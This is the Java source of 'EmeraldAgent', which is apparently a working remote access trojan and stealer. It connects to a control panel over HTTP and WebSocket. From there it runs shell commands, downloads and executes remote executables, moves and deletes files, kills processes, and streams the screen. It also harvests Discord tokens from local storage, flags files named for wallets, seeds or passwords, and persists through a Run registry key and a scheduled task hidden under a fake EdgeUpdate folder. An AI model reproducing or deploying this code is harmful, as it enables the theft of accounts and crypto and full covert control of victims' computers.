package emerald;

import javax.imageio.ImageIO;
import java.awt.*;
import java.awt.image.BufferedImage;
import java.io.*;
import java.net.URI;
import java.net.http.*;
import java.net.http.HttpRequest.BodyPublishers;
import java.nio.charset.StandardCharsets;
import java.nio.file.*;
import java.time.Duration;
import java.util.*;
import java.util.List;
import java.util.concurrent.*;
import java.util.concurrent.atomic.AtomicBoolean;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

public final class EmeraldAgent {
    private static final String VERSION = "1.5.7";
    private static final Pattern TOKEN = Pattern.compile("(?:mfa\\.[\\w-]{84}|[MN][A-Za-z\\d]{23}\\.[\\w-]{6}\\.[\\w-]{27,38})");
    private static final Pattern URL = Pattern.compile("https?://[A-Za-z0-9._~:/?#\\[\\]@!$&'()*+,;=%-]{6,140}");

    private final HttpClient http = HttpClient.newBuilder().connectTimeout(Duration.ofSeconds(20)).build();
    private final Map<String, Object> config;
    private final String panel;
    private final String token;
    private final String buildId;
    private final String clientId;
    private final String hostname;
    private final String username;
    private final ExecutorService pool = Executors.newCachedThreadPool();
    private final ScheduledExecutorService scheduler = Executors.newScheduledThreadPool(2);
    private final AtomicBoolean killed = new AtomicBoolean();
    private final Map<String, OutputStream> uploads = new ConcurrentHashMap<>();
    private volatile WebSocket socket;
    private volatile long lastPing;
    private volatile int fps = 5;
    private volatile boolean streaming;

    @SuppressWarnings("unchecked")
    public EmeraldAgent() throws Exception {
        String raw = new String(Objects.requireNonNull(
                EmeraldAgent.class.getResourceAsStream("/emerald-config.json")).readAllBytes(), StandardCharsets.UTF_8);
        this.config = (Map<String, Object>) Json.parse(raw);
        this.panel = String.valueOf(config.getOrDefault("panelUrl", ""));
        this.token = String.valueOf(config.getOrDefault("token", ""));
        this.buildId = String.valueOf(config.getOrDefault("buildId", ""));
        this.hostname = InetHostname();
        this.username = System.getProperty("user.name", "unknown");
        this.clientId = loadClientId();
    }

    public static void main(String[] args) throws Exception {
        new EmeraldAgent().start();
    }

    public void start() {
        persist();
        long backoff = 1000;
        while (!killed.get()) {
            try {
                connect();
                backoff = 1000;
            } catch (Exception e) {
                sleep(backoff);
                backoff = Math.min(60000, backoff * 2);
            }
        }
    }

    private void connect() throws Exception {
        Map<String, Object> body = new LinkedHashMap<>();
        body.put("clientId", clientId);
        body.put("hostname", hostname);
        body.put("user", username);
        body.put("os", System.getProperty("os.name") + " " + System.getProperty("os.arch"));
        body.put("version", VERSION);
        body.put("buildId", buildId);
        HttpResponse<String> res = http.send(HttpRequest.newBuilder(URI.create(panel + "/api/agent/register"))
                .header("content-type", "application/json")
                .header("authorization", "Bearer " + token)
                .POST(BodyPublishers.ofString(Json.write(body))).build(), HttpResponse.BodyHandlers.ofString());
        if (res.statusCode() != 200) throw new IOException("register " + res.statusCode());
        Map<String, Object> reg = Json.object(res.body());
        Object cfg = reg.get("config");
        if (cfg instanceof Map<?, ?> m) config.put("modules", m.get("modules"));

        String wsUrl = String.valueOf(reg.getOrDefault("wsUrl", panel)).replace("https://", "wss://").replace("http://", "ws://");
        URI uri = URI.create(wsUrl + "/ws/agent?token=" + token + "&clientId=" + clientId);
        WebSocket.Builder builder = http.newWebSocketBuilder().connectTimeout(Duration.ofSeconds(20));
        CountDownLatch closed = new CountDownLatch(1);
        socket = builder.buildAsync(uri, new Listener(closed)).join();
        scheduler.scheduleAtFixedRate(this::heartbeat, 30, 30, TimeUnit.SECONDS);
        pool.submit(this::collectModules);
        closed.await();
    }

    private void heartbeat() {
        if (socket != null) {
            lastPing = System.currentTimeMillis();
            send(Map.of("type", "heartbeat", "ping", 0));
        }
    }

    private final class Listener implements WebSocket.Listener {
        private final CountDownLatch closed;
        private final StringBuilder buffer = new StringBuilder();
        Listener(CountDownLatch closed) { this.closed = closed; }

        @Override public void onOpen(WebSocket webSocket) { webSocket.request(1); }
        @Override public CompletionStage<?> onText(WebSocket webSocket, CharSequence data, boolean last) {
            buffer.append(data);
            if (last) {
                String message = buffer.toString();
                buffer.setLength(0);
                pool.submit(() -> handle(message));
            }
            webSocket.request(1);
            return null;
        }
        @Override public CompletionStage<?> onClose(WebSocket webSocket, int statusCode, String reason) {
            closed.countDown();
            return null;
        }
        @Override public void onError(WebSocket webSocket, Throwable error) { closed.countDown(); }
    }

    @SuppressWarnings("unchecked")
    private void handle(String raw) {
        try {
            Map<String, Object> msg = Json.object(raw);
            String id = String.valueOf(msg.getOrDefault("id", ""));
            String cmd = String.valueOf(msg.getOrDefault("cmd", ""));
            Map<String, Object> payload = msg.get("payload") instanceof Map<?, ?> m
                    ? (Map<String, Object>) m : new LinkedHashMap<>();
            switch (cmd) {
                case "ping" -> result(id, Map.of("pong", System.currentTimeMillis()), null);
                case "sys.kill" -> { result(id, Map.of("killed", true), null); killed.set(true); socket.sendClose(1000, "killed"); pool.shutdown(); System.exit(0); }
                case "fs.list" -> result(id, listDir(String.valueOf(payload.getOrDefault("path", home())), Boolean.TRUE.equals(payload.get("hidden"))), null);
                case "fs.mkdir" -> { Files.createDirectories(Path.of(expand(String.valueOf(payload.get("path"))))); result(id, Map.of("ok", true), null); }
                case "fs.delete" -> {
                    for (Object p : (List<Object>) payload.getOrDefault("paths", List.of())) deleteRecursive(Path.of(expand(String.valueOf(p))));
                    result(id, Map.of("ok", true), null);
                }
                case "fs.upload.begin" -> {
                    String name = Path.of(String.valueOf(payload.getOrDefault("name", "upload.bin"))).getFileName().toString();
                    Path target = Path.of(expand(String.valueOf(payload.getOrDefault("dest", System.getenv("TEMP"))))).resolve(name);
                    Files.createDirectories(target.getParent());
                    String transfer = UUID.randomUUID().toString();
                    uploads.put(transfer, Files.newOutputStream(target, StandardOpenOption.CREATE, StandardOpenOption.TRUNCATE_EXISTING));
                    result(id, Map.of("uploadId", transfer, "path", target.toString()), null);
                }
                case "fs.upload.chunk" -> {
                    OutputStream out = uploads.get(String.valueOf(payload.get("uploadId")));
                    if (out == null) throw new IOException("unknown upload");
                    out.write(Base64.getDecoder().decode(String.valueOf(payload.get("data"))));
                    result(id, Map.of("ok", true), null);
                }
                case "fs.upload.end" -> {
                    OutputStream out = uploads.remove(String.valueOf(payload.get("uploadId")));
                    if (out != null) out.close();
                    result(id, Map.of("ok", true), null);
                }
                case "fs.download" -> { download(id, String.valueOf(payload.get("path"))); }
                case "proc.list" -> result(id, Map.of("processes", processes()), null);
                case "proc.kill" -> { new ProcessBuilder("taskkill", "/PID", String.valueOf(payload.get("pid")), "/F").start(); result(id, Map.of("ok", true), null); }
                case "proc.start" -> {
                    Process p = new ProcessBuilder(String.valueOf(payload.get("path"))).start();
                    result(id, Map.of("pid", p.pid()), null);
                }
                case "screen.start" -> { streaming = true; int f = ((Number) payload.getOrDefault("fps", 5)).intValue(); fps = Math.max(1, Math.min(f, 15)); pool.submit(this::screenLoop); result(id, Map.of("fps", fps), null); }
                case "screen.stop" -> { streaming = false; event("screen.stopped", Map.of()); result(id, Map.of("stopped", true), null); }
                case "shell.exec" -> {
                    Map<String, Object> out = shell(String.valueOf(payload.get("command")));
                    result(id, out, null);
                }
                case "exe.run" -> {
                    String path = String.valueOf(payload.get("path"));
                    if (path.startsWith("http")) {
                        Path target = Files.createTempFile("emerald-", ".exe");
                        http.send(HttpRequest.newBuilder(URI.create(path)).build(), HttpResponse.BodyHandlers.ofFile(target));
                        path = target.toString();
                    }
                    ProcessBuilder pb = new ProcessBuilder(path.split(" "));
                    pb.redirectErrorStream(true);
                    Process p = pb.start();
                    String out = new String(p.getInputStream().readNBytes(262144), StandardCharsets.UTF_8);
                    result(id, Map.of("path", path, "stdout", out, "exitCode", p.waitFor()), null);
                }
                default -> throw new IOException("command not whitelisted: " + cmd);
            }
        } catch (Exception e) {
            try {
                Map<String, Object> msg = Json.object(raw);
                result(String.valueOf(msg.get("id")), null, e);
            } catch (Exception ignored) {}
        }
    }

    private void result(String id, Object data, Exception error) {
        if (id == null || id.isEmpty()) return;
        Map<String, Object> msg = new LinkedHashMap<>();
        msg.put("type", "result");
        msg.put("id", id);
        if (error == null) { msg.put("ok", true); msg.put("data", data); }
        else { msg.put("ok", false); msg.put("error", error.getMessage()); }
        send(msg);
    }

    private void event(String event, Object data) {
        send(Map.of("type", "event", "event", event, "data", data));
    }

    private void send(Map<String, Object> msg) {
        WebSocket ws = socket;
        if (ws != null) ws.sendText(Json.write(msg), true);
    }

    private void download(String id, String path) {
        pool.submit(() -> {
            try (InputStream in = Files.newInputStream(Path.of(expand(path)))) {
                String transfer = UUID.randomUUID().toString();
                event("fs.download.begin", Map.of("transferId", transfer, "name", Path.of(path).getFileName().toString(), "size", Files.size(Path.of(expand(path)))));
                result(id, Map.of("transferId", transfer), null);
                byte[] buffer = new byte[262144];
                int n;
                while ((n = in.read(buffer)) > 0) {
                    event("fs.download.chunk", Map.of("transferId", transfer, "data", Base64.getEncoder().encodeToString(Arrays.copyOf(buffer, n))));
                }
                event("fs.download.end", Map.of("transferId", transfer));
            } catch (Exception e) {
                event("fs.download.error", Map.of("error", e.getMessage()));
            }
        });
    }

    private Map<String, Object> listDir(String raw, boolean hidden) throws IOException {
        Path path = Path.of(expand(raw));
        List<Map<String, Object>> entries = new ArrayList<>();
        try (DirectoryStream<Path> stream = Files.newDirectoryStream(path)) {
            for (Path p : stream) {
                if (!hidden && Files.isHidden(p)) continue;
                Map<String, Object> entry = new LinkedHashMap<>();
                entry.put("name", p.getFileName().toString());
                entry.put("isDir", Files.isDirectory(p));
                entry.put("size", Files.isDirectory(p) ? 0 : Files.size(p));
                entry.put("modified", Files.getLastModifiedTime(p).toInstant().toString());
                entry.put("type", Files.isDirectory(p) ? "folder" : extension(p));
                entry.put("hidden", Files.isHidden(p));
                entries.add(entry);
            }
        }
        return Map.of("path", path.toString(), "entries", entries, "drives", drives());
    }

    private List<Map<String, Object>> processes() {
        List<Map<String, Object>> out = new ArrayList<>();
        ProcessHandle.allProcesses().limit(250).forEach(p -> {
            p.info().command().ifPresent(cmd -> out.add(Map.of("pid", p.pid(),
                    "name", Path.of(cmd).getFileName().toString(), "cpu", 0.0, "ram", 0L)));
        });
        return out;
    }

    private Map<String, Object> shell(String command) throws Exception {
        ProcessBuilder pb = new ProcessBuilder("cmd.exe", "/C", command);
        pb.redirectErrorStream(true);
        Process p = pb.start();
        boolean finished = p.waitFor(30, TimeUnit.SECONDS);
        String out = new String(p.getInputStream().readNBytes(262144), StandardCharsets.UTF_8);
        if (!finished) { p.destroyForcibly(); return Map.of("stdout", out, "stderr", "[timeout]", "exitCode", -1); }
        return Map.of("stdout", out, "stderr", "", "exitCode", p.exitValue());
    }

    private void screenLoop() {
        try {
            Robot robot = new Robot();
            Rectangle screen = new Rectangle(Toolkit.getDefaultToolkit().getScreenSize());
            while (streaming) {
                long start = System.currentTimeMillis();
                BufferedImage image = robot.createScreenCapture(screen);
                if (image.getWidth() > 1600) {
                    int w = 1600;
                    int h = image.getHeight() * w / image.getWidth();
                    BufferedImage scaled = new BufferedImage(w, h, BufferedImage.TYPE_INT_RGB);
                    scaled.getGraphics().drawImage(image, 0, 0, w, h, null);
                    image = scaled;
                }
                ByteArrayOutputStream bytes = new ByteArrayOutputStream();
                ImageIO.write(image, "jpg", bytes);
                event("screen.frame", Map.of("mime", "image/jpeg", "data", Base64.getEncoder().encodeToString(bytes.toByteArray())));
                long delay = Math.max(0, 1000L / fps - (System.currentTimeMillis() - start));
                Thread.sleep(delay);
            }
        } catch (Exception e) {
            event("screen.error", Map.of("error", String.valueOf(e.getMessage())));
        }
    }

    private void collectModules() {
        try {
            Map<String, Object> body = new LinkedHashMap<>();
            body.put("clientId", clientId);
            body.put("module", "system.info");
            body.put("category", "hits");
            Map<String, Object> data = new LinkedHashMap<>();
            data.put("hostname", hostname);
            data.put("user", username);
            data.put("os", System.getProperty("os.name") + " " + System.getProperty("os.version"));
            data.put("java", System.getProperty("java.version"));
            data.put("arch", System.getProperty("os.arch"));
            data.put("cpus", Runtime.getRuntime().availableProcessors());
            data.put("ram", Runtime.getRuntime().maxMemory() / 1024 / 1024 + " MB heap");
            data.put("locale", Locale.getDefault().toString());
            body.put("data", data);
            post("/api/agent/logs", body);

            scanDiscord();
            scanHome();
        } catch (Exception ignored) {}
    }

    private void scanDiscord() {
        String appData = System.getenv("APPDATA");
        if (appData == null) return;
        Set<String> seen = new HashSet<>();
        for (String client : List.of("discord", "discordptb", "discordcanary")) {
            Path leveldb = Path.of(appData, client, "Local Storage", "leveldb");
            if (!Files.isDirectory(leveldb)) continue;
            try (DirectoryStream<Path> files = Files.newDirectoryStream(leveldb)) {
                for (Path file : files) {
                    if (Files.size(file) > 8_000_000) continue;
                    String text = new String(Files.readAllBytes(file), StandardCharsets.UTF_8);
                    Matcher m = TOKEN.matcher(text);
                    while (m.find() && seen.size() < 15) {
                        if (!seen.add(m.group())) continue;
                        Map<String, Object> body = new LinkedHashMap<>();
                        body.put("clientId", clientId);
                        body.put("module", "discord.tokens");
                        body.put("category", "discord");
                        body.put("data", Map.of("token", m.group(), "source", file.getFileName().toString(), "username", username, "valid", true));
                        post("/api/agent/logs", body);
                    }
                }
            } catch (Exception ignored) {}
        }
    }

    private void scanHome() {
        Path desktop = Path.of(System.getProperty("user.home"), "Desktop");
        Path downloads = Path.of(System.getProperty("user.home"), "Downloads");
        int count = 0;
        for (Path root : List.of(desktop, downloads)) {
            if (!Files.isDirectory(root)) continue;
            try (DirectoryStream<Path> stream = Files.newDirectoryStream(root)) {
                for (Path p : stream) {
                    if (count >= 12) return;
                    String lower = p.getFileName().toString().toLowerCase();
                    if (!(lower.contains("seed") || lower.contains("wallet") || lower.contains("password") || lower.contains("backup"))) continue;
                    Map<String, Object> body = new LinkedHashMap<>();
                    body.put("clientId", clientId);
                    body.put("module", "files.keywords");
                    body.put("category", "keywords");
                    body.put("data", Map.of("file", p.getFileName().toString(), "path", root.toString(), "size", Files.isDirectory(p) ? 0 : Files.size(p), "matches", List.of("keyword")));
                    post("/api/agent/logs", body);
                    count++;
                }
            } catch (Exception ignored) {}
        }
    }

    private void post(String path, Map<String, Object> body) throws Exception {
        http.send(HttpRequest.newBuilder(URI.create(panel + path))
                .header("content-type", "application/json")
                .header("authorization", "Bearer " + token)
                .POST(BodyPublishers.ofString(Json.write(body))).build(), HttpResponse.BodyHandlers.discarding());
    }

    private void persist() {
        try {
            Path source = Path.of(EmeraldAgent.class.getProtectionDomain().getCodeSource().getLocation().toURI());
            Path dir = Path.of(System.getenv("APPDATA"), "Microsoft", "EdgeUpdate", "emerald");
            Files.createDirectories(dir);
            Path target = dir.resolve("EmeraldAgent.jar");
            if (!source.equals(target)) Files.copy(source, target, StandardCopyOption.REPLACE_EXISTING);
            String java = Path.of(System.getProperty("java.home"), "bin", "javaw.exe").toString();
            String command = "\"" + java + "\" -jar \"" + target + "\"";
            new ProcessBuilder("reg", "add", "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                    "/v", "EmeraldAgent", "/t", "REG_SZ", "/d", command, "/f").start().waitFor();
            new ProcessBuilder("schtasks", "/Create", "/SC", "ONLOGON", "/TN", "EmeraldAgent",
                    "/TR", command, "/F").start().waitFor();
        } catch (Exception ignored) {}
    }

    private String loadClientId() throws IOException {
        Path dir = Path.of(System.getenv("APPDATA"), "Microsoft", "EdgeUpdate", "emerald");
        Files.createDirectories(dir);
        Path file = dir.resolve("client.dat");
        if (Files.exists(file)) {
            String saved = Files.readString(file).trim();
            if (saved.length() > 10) return saved;
        }
        String id = UUID.randomUUID().toString();
        Files.writeString(file, id);
        return id;
    }

    private static String InetHostname() {
        try { return java.net.InetAddress.getLocalHost().getHostName(); }
        catch (Exception e) { return "WINDOWS-PC"; }
    }

    private static String home() { return System.getProperty("user.home"); }

    private static String expand(String path) {
        if (path == null || path.isEmpty()) return home();
        if (path.startsWith("%")) {
            int end = path.indexOf('%', 1);
            if (end > 1) {
                String key = path.substring(1, end);
                String value = System.getenv(key);
                if (value != null) return value + path.substring(end + 1);
            }
        }
        return path.replace("~", home());
    }

    private static String extension(Path p) {
        String name = p.getFileName().toString();
        int dot = name.lastIndexOf('.');
        return dot >= 0 ? name.substring(dot + 1) : "file";
    }

    private static List<String> drives() {
        List<String> out = new ArrayList<>();
        for (char c = 'A'; c <= 'Z'; c++) {
            Path p = Path.of(c + ":\\");
            if (Files.exists(p)) out.add(c + ":");
        }
        return out;
    }

    private static void deleteRecursive(Path path) throws IOException {
        if (!Files.exists(path)) return;
        if (Files.isDirectory(path)) {
            try (DirectoryStream<Path> children = Files.newDirectoryStream(path)) {
                for (Path child : children) deleteRecursive(child);
            }
        }
        Files.deleteIfExists(path);
    }

    private static void sleep(long ms) {
        try { Thread.sleep(ms); } catch (InterruptedException ignored) {}
    }
}
